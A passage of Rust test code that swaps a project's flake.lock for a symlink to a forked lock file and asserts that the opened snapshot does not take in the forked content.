    let (elsewhere, lock) = (me.home("elsewhere"), me.places.profile.join("flake.lock"));
    std::fs::write(&elsewhere, lock_of(FORK)).unwrap();
    std::fs::remove_file(&lock).unwrap();
    std::os::unix::fs::symlink(&elsewhere, &lock).unwrap();
    let source = me.places.profile.to_str().unwrap();
    let world = Release::new(true);
    let opener = open::Opener::default();
    for build in [None, Some("1.0")] {
        if let Ok(opened) = opener.open_with(me.here(), source, None, build, Some(&world)) {
            let lock =
                std::fs::read_to_string(me.snapshot(&opened.snapshot).folder.join("flake.lock"));
            assert!(!lock.unwrap_or_default().contains(FORK), "{build:?}");
        }
    }
}
